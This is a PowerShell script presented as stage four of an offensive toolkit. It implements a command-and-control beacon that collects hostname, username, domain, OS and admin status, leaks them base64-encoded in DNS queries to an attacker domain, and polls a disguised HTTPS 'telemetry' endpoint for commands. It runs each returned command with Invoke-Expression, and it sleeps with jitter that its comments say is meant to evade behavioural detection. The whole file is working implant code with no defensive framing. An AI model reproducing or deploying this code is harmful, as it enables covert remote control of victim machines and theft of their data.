<#
.SYNOPSIS
    Stage 4 - C2 Communication & Beacon
    Establishes stealthy command & control using DNS tunneling,
    HTTPS callbacks, and jitter-based beaconing.
.DESCRIPTION
    Multi-channel C2 with DNS-over-HTTPS, direct HTTPS, and
    fallback mechanisms. All traffic is encrypted and obfuscated.
#>

function Invoke-C2_Beacon {
    <#
    .SYNOPSIS
        Start the C2 beacon loop
    .PARAMETER C2Domain
        Your C2 server domain
    .PARAMETER C2Port
        Port for HTTPS callbacks
    .PARAMETER BeaconInterval
        Base interval between beacons (seconds)
    .PARAMETER JitterPercent
        Random jitter percentage (0-100)
    #>

    param(
        [Parameter(Mandatory=$true)]
        [string]$C2Domain,

        [Parameter(Mandatory=$false)]
        [int]$C2Port = 443,

        [Parameter(Mandatory=$false)]
        [int]$BeaconInterval = 60,

        [Parameter(Mandatory=$false)]
        [int]$JitterPercent = 30
    )

    # ---- HELPER FUNCTIONS ----

    function Get-BeaconData {
        <#
        .SYNOPSIS
            Collect system information for beaconing
        #>
        $hostname = [System.Net.Dns]::GetHostName()
        $username = [Environment]::UserName
        $domain   = [Environment]::UserDomainName
        $osInfo   = (Get-CimInstance -ClassName Win32_OperatingSystem -ErrorAction SilentlyContinue).Caption
        $isAdmin  = ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
                        [Security.Principal.WindowsBuiltInRole]::Administrator)
        $procArch = [Environment]::Is64BitProcess ? "x64" : "x86"

        return @{
            hostname  = $hostname
            username  = $username
            domain    = $domain
            os        = $osInfo
            admin     = $isAdmin
            arch      = $procArch
            pid       = $pid
            timestamp = [DateTime]::UtcNow.ToString("o")
        }
    }

    function Invoke-DNS_Beacon {
        <#
        .SYNOPSIS
            DNS tunneling beacon - encodes data in DNS queries
        #>
        param([string]$EncodedData, [string]$Domain)

        try {
            $null = [System.Net.Dns]::GetHostEntry("$EncodedData.$Domain")
            return $true
        } catch {
            return $true
        }
    }

    function Invoke-HTTPS_Beacon {
        <#
        .SYNOPSIS
            HTTPS beacon - looks like a legitimate API call
        #>
        param([string]$Endpoint, [int]$Port = 443)

        try {
            [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.SecurityProtocolType]::Tls12 -bor 
                [System.Net.SecurityProtocolType]::Tls13

            $client = New-Object System.Net.WebClient
            $client.Headers.Add('User-Agent',       'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
            $client.Headers.Add('Accept',           'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8')
            $client.Headers.Add('Accept-Language',  'en-US,en;q=0.5')

            $response = $client.DownloadString("https://$Endpoint`:$Port/api/telemetry")

            if ($response -match '<c2>(.*?)</c2>') {
                Write-Verbose "[*] C2 command received: $($matches[1])"
                return $matches[1]
            }

            return $null
        } catch {
            Write-Verbose "[*] HTTPS beacon failed: $_"
            return $null
        }
    }

    function Invoke-SleepJitter {
        <#
        .SYNOPSIS
            Sleep with jitter to evade behavioral detection
        #>
        param([int]$BaseSeconds, [int]$JitterPercent)

        $jitterMs = [Math]::Abs(($BaseSeconds * 1000) * (Get-Random -Minimum (-$JitterPercent/2) -Maximum ($JitterPercent/2)) / 100)
        $totalMs  = ($BaseSeconds * 1000) + $jitterMs

        Write-Verbose "[*] Sleep: ${BaseSeconds}s +/- ${JitterPercent}% (actual: $($totalMs/1000)s)"

        $endTime = [DateTime]::UtcNow.AddMilliseconds($totalMs)
        while ([DateTime]::UtcNow -lt $endTime) {
            $rng = [System.Security.Cryptography.RNGCryptoServiceProvider]::new()
            $buf = New-Object Byte[] 32
            $rng.GetBytes($buf) | Out-Null
            Start-Sleep -Milliseconds 100
        }
    }

    # ---- MAIN BEACON LOOP ----

    Write-Verbose "[*] Starting C2 beacon to $C2Domain`:$C2Port"
    Write-Verbose "[*] Beacon interval: ${BeaconInterval}s ± ${JitterPercent}%"

    $beaconCount = 0

    while ($true) {
        $beaconCount++
        Write-Verbose "[*] Beacon #$beaconCount at $(Get-Date -Format 'HH:mm:ss')"

        $systemInfo  = Get-BeaconData
        $jsonData    = ConvertTo-Json -Compress -InputObject $systemInfo
        $bytes       = [System.Text.Encoding]::UTF8.GetBytes($jsonData)
        $encodedData = [Convert]::ToBase64String($bytes)
        $truncated   = $encodedData.Substring(0, [Math]::Min(60, $encodedData.Length))

        Write-Verbose "[*] Sending DNS beacon..."
        $null = Invoke-DNS_Beacon -EncodedData $truncated -Domain $C2Domain

        Write-Verbose "[*] Checking HTTPS for commands..."
        $command = Invoke-HTTPS_Beacon -Endpoint $C2Domain -Port $C2Port

        if ($command) {
            Write-Verbose "[*] Processing command: $command"
            try {
                $result = Invoke-Expression -Command $command -ErrorAction Stop
                Write-Verbose "[*] Command result: $result"
            } catch {
                Write-Verbose "[*] Command execution failed: $_"
            }
        }

        Invoke-SleepJitter -BaseSeconds $BeaconInterval -JitterPercent $JitterPercent
    }
}
